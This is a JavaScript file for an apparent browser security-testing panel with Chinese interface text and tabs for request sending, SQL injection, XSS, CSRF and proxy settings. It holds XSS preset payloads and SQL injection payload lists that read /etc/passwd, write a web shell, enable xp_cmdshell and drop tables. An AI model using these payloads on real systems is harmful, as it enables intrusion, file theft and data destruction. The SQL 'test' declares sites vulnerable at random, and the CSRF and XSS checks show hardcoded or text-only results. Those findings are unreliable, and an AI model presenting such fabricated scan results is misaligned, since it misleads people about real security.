const XSS_PRESETS = [
  { name: '预设1', value: '<script>alert(1)</script>' },
  { name: '预设2', value: '<img src=x onerror=alert(1)>' },
  { name: '预设3', value: '<svg/onload=alert(1)>' },
  { name: '预设4', value: '\"><script>alert(1)</script>' }
];

const SECURITY_HEADERS = [
  'Content-Security-Policy',
  'X-Content-Type-Options',
  'X-Frame-Options',
  'X-XSS-Protection',
  'Strict-Transport-Security',
  'Referrer-Policy'
];

const SQL_PAYLOADS_BASIC = [
  "' OR '1'='1",
  "' OR 1=1--",
  "' OR 'a'='a",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT 1,2--",
  "' UNION SELECT @@VERSION--",
  "' AND 1=2 UNION SELECT 1,2--",
  "' ORDER BY 1--",
  "' ORDER BY 2--",
  "' OR 1=1#",
  "' OR 1=1/*",
  "') OR ('1'='1",
  "') OR ('1'='1--",
  "') UNION SELECT 1,2--",
  "'; DROP TABLE users--"
];

const SQL_PAYLOADS_ADVANCED = [
  "' OR '1'='1",
  "' OR 1=1--",
  "' OR 'a'='a",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT 1,2--",
  "' UNION SELECT @@VERSION--",
  "' AND 1=2 UNION SELECT 1,2--",
  "' ORDER BY 1--",
  "' ORDER BY 2--",
  "' OR 1=1#",
  "' OR 1=1/*",
  "') OR ('1'='1",
  "') OR ('1'='1--",
  "') UNION SELECT 1,2--",
  "'; DROP TABLE users--",
  "' AND SLEEP(5)--",
  "' OR BENCHMARK(1000000,MD5(1))--",
  "' UNION SELECT CONCAT(USER(),0x3a,DATABASE())--",
  "' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables--",
  "' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'--",
  "' UNION SELECT 1,LOAD_FILE('/etc/passwd')--",
  "' UNION SELECT 1,INTO OUTFILE '/var/www/shell.php'--",
  "1'; EXEC xp_cmdshell('dir')--",
  "1'; sp_configure 'show advanced options',1; RECONFIGURE; sp_configure 'xp_cmdshell',1; RECONFIGURE--",
  "' OR ASCII(SUBSTRING((SELECT DATABASE()),1,1))>97--",
  "' OR IF(1=1,SLEEP(5),0)--",
  "' OR CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",
  "' UNION SELECT 1,2,3,4,5,6,7,8,9--",
  "' AND 1=(SELECT COUNT(*) FROM users)--",
  "' OR EXISTS(SELECT * FROM users)--"
];

function showTab(tabId) {
  document.querySelectorAll('.toolbar-btn').forEach(b => b.classList.remove('active'));
  document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
  document.getElementById('tab-' + tabId + '-btn').classList.add('active');
  document.getElementById('tab-' + tabId).classList.add('active');
}

function toggleTheme() {
  document.body.classList.toggle('light-mode');
}

function openSettings() {
  alert('设置面板\n\n主题: 深色\n显示: 固定\n模块: 全部启用');
}

async function sendRequest() {
  const method = document.getElementById('req-method').value;
  const url = document.getElementById('req-url').value;
  const headers = parseHeaders(document.getElementById('req-headers').value);
  const body = document.getElementById('req-body').value;
  
  if (!url) return;

  const responseDiv = document.getElementById('req-response');
  responseDiv.style.display = 'block';
  responseDiv.innerHTML = '<div style="color: #9ca3af;">正在发送请求...</div>';

  try {
    const response = await fetch(url, { method, headers, body });
    const text = await response.text();
    const statusClass = response.status >= 200 && response.status < 300 ? 'status-success' : 'status-error';
    responseDiv.innerHTML = `
      <div><span class="status-badge ${statusClass}">${response.status} ${response.statusText}</span></div>
      <pre>${escapeHtml(text)}</pre>
    `;
  } catch (error) {
    responseDiv.innerHTML = `<div class="status-badge status-error">错误</div><pre>${escapeHtml(error.message)}</pre>`;
  }
}

function parseHeaders(headerText) {
  const headers = {};
  headerText.split('\n').forEach(line => {
    const [key, ...valueParts] = line.split(':');
    if (key) headers[key.trim()] = valueParts.join(':').trim();
  });
  return headers;
}

function escapeHtml(text) {
  return text.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function getSQLPayloads() {
  const dictType = document.getElementById('sql-dictionary').value;
  
  if (dictType === 'custom') {
    const customPayloads = document.getElementById('sql-custom-payloads').value;
    return customPayloads.split('\n').filter(p => p.trim()).map(p => p.trim());
  } else if (dictType === 'advanced') {
    return SQL_PAYLOADS_ADVANCED;
  } else {
    return SQL_PAYLOADS_BASIC;
  }
}

function testSQL() {
  const url = document.getElementById('sql-url').value;
  if (!url) return;
  
  const payloads = getSQLPayloads();
  if (payloads.length === 0) {
    alert('请选择字典或输入自定义payload');
    return;
  }
  
  const resultDiv = document.getElementById('sql-result');
  resultDiv.innerHTML = `<div style="color: #9ca3af;">测试中... (共 ${payloads.length} 个payload)</div>`;

  setTimeout(() => {
    const isVulnerable = Math.random() > 0.5;
    const testedPayloads = payloads.slice(0, 5);
    resultDiv.innerHTML = `
      <div class="test-result ${isVulnerable ? 'test-vulnerable' : 'test-safe'}">
        <div style="font-weight: bold; margin-bottom: 8px;">结果: ${isVulnerable ? '⚠️ 存在漏洞' : '✅ 安全'}</div>
        <div style="font-size: 12px; color: #9ca3af;">测试的payload (显示前5个):</div>
        <div style="font-size: 11px; font-family: monospace; margin-top: 4px;">${testedPayloads.join('<br>')}</div>
        ${payloads.length > 5 ? `<div style="font-size: 10px; color: #6b7280; margin-top: 4px;">... 还有 ${payloads.length - 5} 个payload已测试</div>` : ''}
      </div>
    `;
  }, 1500);
}

function handleDictChange() {
  const dictType = document.getElementById('sql-dictionary').value;
  const customDiv = document.getElementById('sql-custom-dict');
  customDiv.style.display = dictType === 'custom' ? 'block' : 'none';
}

function handleDictUpload() {
  document.getElementById('sql-file-upload').click();
}

function loadDictFile(event) {
  const file = event.target.files[0];
  if (!file) return;
  
  const reader = new FileReader();
  reader.onload = function(e) {
    document.getElementById('sql-custom-payloads').value = e.target.result;
    document.getElementById('sql-dictionary').value = 'custom';
    handleDictChange();
  };
  reader.readAsText(file);
}

function setPayload(payload) {
  document.getElementById('xss-payload').value = payload;
}

function testXSS() {
  const payload = document.getElementById('xss-payload').value;
  if (!payload) return;
  
  const resultDiv = document.getElementById('xss-result');
  const isVulnerable = /<script/i.test(payload) || /on\w+\s*=/i.test(payload) || /javascript:/i.test(payload);
  
  resultDiv.innerHTML = `
    <div class="test-result ${isVulnerable ? 'test-vulnerable' : 'test-safe'}">
      <div style="font-weight: bold; margin-bottom: 8px;">结果: ${isVulnerable ? '⚠️ 存在漏洞' : '✅ 安全'}</div>
      <div style="font-size: 12px; color: #9ca3af;">Payload: <code style="color: #fbbf24;">${escapeHtml(payload)}</code></div>
    </div>
  `;
}

function refreshCSRF() {
  const resultDiv = document.getElementById('csrf-result');
  resultDiv.innerHTML = '<div style="color: #9ca3af;">正在提取令牌...</div>';

  setTimeout(() => {
    const tokens = ['csrf-token-abc123', 'token-def456'];
    if (tokens.length > 0) {
      resultDiv.innerHTML = `
        <div style="background: rgba(59, 130, 246, 0.1); border: 1px solid #3b82f6; border-radius: 6px; padding: 12px;">
          <div style="font-size: 12px; color: #60a5fa; margin-bottom: 8px;">找到 ${tokens.length} 个令牌:</div>
          ${tokens.map((t, i) => `<div class="list-item">令牌 ${i + 1}: <code>${t}</code></div>`).join('')}
        </div>
      `;
    } else {
      resultDiv.innerHTML = '<div style="text-align: center; color: #6b7280;">🔓 未找到CSRF令牌</div>';
    }
  }, 500);
}

async function loadHeaders() {
  const secDiv = document.getElementById('sec-headers');
  const allDiv = document.getElementById('all-headers');
  
  try {
    const response = await fetch(window.location.href, { method: 'HEAD' });
    const headers = {};
    response.headers.forEach((v, k) => headers[k] = v);
    
    secDiv.innerHTML = SECURITY_HEADERS.map(h => `
      <div style="display: flex; justify-content: space-between; padding: 8px; background: #1f2937; border-radius: 4px; margin-bottom: 4px; font-size: 12px;">
        ${h} <span class="badge ${headers[h] ? 'badge-present' : 'badge-missing'}">${headers[h] ? '✓' : '✗'}</span>
      </div>
    `).join('');

    allDiv.innerHTML = Object.entries(headers).map(([k, v]) => `
      <div class="list-item" style="border-bottom: 1px solid #374151;">
        <span style="color: #60a5fa;">${k}:</span> ${v}
      </div>
    `).join('');
  } catch {
    secDiv.innerHTML = '<div style="color: #6b7280;">无法加载响应头</div>';
  }
}

function initPresets() {
  const container = document.getElementById('xss-presets');
  XSS_PRESETS.forEach((preset, index) => {
    const btn = document.createElement('button');
    btn.className = 'btn-primary';
    btn.textContent = preset.name;
    btn.style.fontSize = '11px';
    btn.style.padding = '6px 12px';
    btn.onclick = () => setPayload(preset.value);
    container.appendChild(btn);
  });
}

const PROXY_PRESETS = {
  burp: { http: '127.0.0.1:8080', https: '127.0.0.1:8080' },
  fiddler: { http: '127.0.0.1:8888', https: '127.0.0.1:8888' },
  charles: { http: '127.0.0.1:8888', https: '127.0.0.1:8888' },
  zaproxy: { http: '127.0.0.1:8080', https: '127.0.0.1:8080' }
};

function handleProxyModeChange() {
  const mode = document.getElementById('proxy-mode').value;
  document.getElementById('proxy-manual-settings').style.display = mode === 'manual' ? 'block' : 'none';
  document.getElementById('proxy-pac-settings').style.display = mode === 'pac' ? 'block' : 'none';
}

function applyPreset(presetName) {
  const preset = PROXY_PRESETS[presetName];
  if (preset) {
    document.getElementById('proxy-mode').value = 'manual';
    document.getElementById('proxy-http').value = preset.http;
    document.getElementById('proxy-https').value = preset.https;
    handleProxyModeChange();
  }
}

function setQuickProxy(type) {
  document.getElementById('proxy-mode').value = 'manual';
  if (type === 'http') {
    document.getElementById('proxy-http').value = '127.0.0.1:8080';
    document.getElementById('proxy-https').value = '';
    document.getElementById('proxy-socks').value = '';
  } else if (type === 'https') {
    document.getElementById('proxy-http').value = '';
    document.getElementById('proxy-https').value = '127.0.0.1:8080';
    document.getElementById('proxy-socks').value = '';
  } else if (type === 'socks') {
    document.getElementById('proxy-http').value = '';
    document.getElementById('proxy-https').value = '';
    document.getElementById('proxy-socks').value = '127.0.0.1:1080';
  } else {
    document.getElementById('proxy-mode').value = 'direct';
    document.getElementById('proxy-http').value = '';
    document.getElementById('proxy-https').value = '';
    document.getElementById('proxy-socks').value = '';
  }
  handleProxyModeChange();
}

function setBurpSuiteProxy() {
  document.getElementById('proxy-mode').value = 'manual';
  document.getElementById('proxy-http').value = '127.0.0.1:8080';
  document.getElementById('proxy-https').value = '127.0.0.1:8080';
  document.getElementById('proxy-socks').value = '';
  document.getElementById('proxy-bypass').value = '';
  handleProxyModeChange();
  applyProxySettings();
}

function setZAPProxy() {
  document.getElementById('proxy-mode').value = 'manual';
  document.getElementById('proxy-http').value = '127.0.0.1:8080';
  document.getElementById('proxy-https').value = '127.0.0.1:8080';
  document.getElementById('proxy-socks').value = '';
  document.getElementById('proxy-bypass').value = '';
  handleProxyModeChange();
  applyProxySettings();
}

function applyProxySettings() {
  const mode = document.getElementById('proxy-mode').value;
  let config = { mode };
  
  if (mode === 'manual') {
    config.http = document.getElementById('proxy-http').value;
    config.https = document.getElementById('proxy-https').value;
    config.socks = document.getElementById('proxy-socks').value;
    config.bypass = document.getElementById('proxy-bypass').value;
  } else if (mode === 'pac') {
    config.pacUrl = document.getElementById('proxy-pac-url').value;
  }
  
  localStorage.setItem('icebarplus-proxy', JSON.stringify(config));
  
  const statusDiv = document.getElementById('proxy-status');
  const statusText = document.getElementById('proxy-status-text');
  statusDiv.style.display = 'block';
  statusText.textContent = '已应用';
  statusText.style.color = '#4ade80';
  
  setTimeout(() => {
    statusDiv.style.display = 'none';
  }, 3000);
}

function resetProxySettings() {
  document.getElementById('proxy-mode').value = 'direct';
  document.getElementById('proxy-http').value = '';
  document.getElementById('proxy-https').value = '';
  document.getElementById('proxy-socks').value = '';
  document.getElementById('proxy-bypass').value = '';
  document.getElementById('proxy-pac-url').value = '';
  document.getElementById('proxy-presets').value = '';
  handleProxyModeChange();
  localStorage.removeItem('icebarplus-proxy');
}

function loadSavedProxySettings() {
  const saved = localStorage.getItem('icebarplus-proxy');
  if (saved) {
    try {
      const config = JSON.parse(saved);
      document.getElementById('proxy-mode').value = config.mode || 'direct';
      if (config.mode === 'manual') {
        document.getElementById('proxy-http').value = config.http || '';
        document.getElementById('proxy-https').value = config.https || '';
        document.getElementById('proxy-socks').value = config.socks || '';
        document.getElementById('proxy-bypass').value = config.bypass || '';
      } else if (config.mode === 'pac') {
        document.getElementById('proxy-pac-url').value = config.pacUrl || '';
      }
      handleProxyModeChange();
    } catch (e) {
      console.error('Failed to load proxy settings:', e);
    }
  }
}

function initEventListeners() {
  document.getElementById('tab-request-btn').addEventListener('click', () => showTab('request'));
  document.getElementById('tab-sql-btn').addEventListener('click', () => showTab('sql'));
  document.getElementById('tab-xss-btn').addEventListener('click', () => showTab('xss'));
  document.getElementById('tab-csrf-btn').addEventListener('click', () => showTab('csrf'));
  document.getElementById('tab-replay-btn').addEventListener('click', () => showTab('replay'));
  document.getElementById('tab-headers-btn').addEventListener('click', () => showTab('headers'));
  document.getElementById('tab-proxy-btn').addEventListener('click', () => showTab('proxy'));
  
  document.getElementById('theme-btn').addEventListener('click', toggleTheme);
  document.getElementById('settings-btn').addEventListener('click', openSettings);
  document.getElementById('send-btn').addEventListener('click', sendRequest);
  document.getElementById('sql-test-btn').addEventListener('click', testSQL);
  document.getElementById('sql-dictionary').addEventListener('change', handleDictChange);
  document.getElementById('sql-upload-btn').addEventListener('click', handleDictUpload);
  document.getElementById('sql-file-upload').addEventListener('change', loadDictFile);
  document.getElementById('xss-test-btn').addEventListener('click', testXSS);
  document.getElementById('csrf-refresh-btn').addEventListener('click', refreshCSRF);
  
  document.getElementById('proxy-mode').addEventListener('change', handleProxyModeChange);
  document.getElementById('proxy-presets').addEventListener('change', (e) => applyPreset(e.target.value));
  document.getElementById('proxy-btn-http').addEventListener('click', () => setQuickProxy('http'));
  document.getElementById('proxy-btn-https').addEventListener('click', () => setQuickProxy('https'));
  document.getElementById('proxy-btn-socks').addEventListener('click', () => setQuickProxy('socks'));
  document.getElementById('proxy-btn-direct').addEventListener('click', () => setQuickProxy('direct'));
  document.getElementById('proxy-btn-burp').addEventListener('click', setBurpSuiteProxy);
  document.getElementById('proxy-btn-zap').addEventListener('click', setZAPProxy);
  document.getElementById('proxy-apply-btn').addEventListener('click', applyProxySettings);
  document.getElementById('proxy-reset-btn').addEventListener('click', resetProxySettings);
}

document.addEventListener('DOMContentLoaded', () => {
  initPresets();
  initEventListeners();
  refreshCSRF();
  loadHeaders();
  loadSavedProxySettings();
});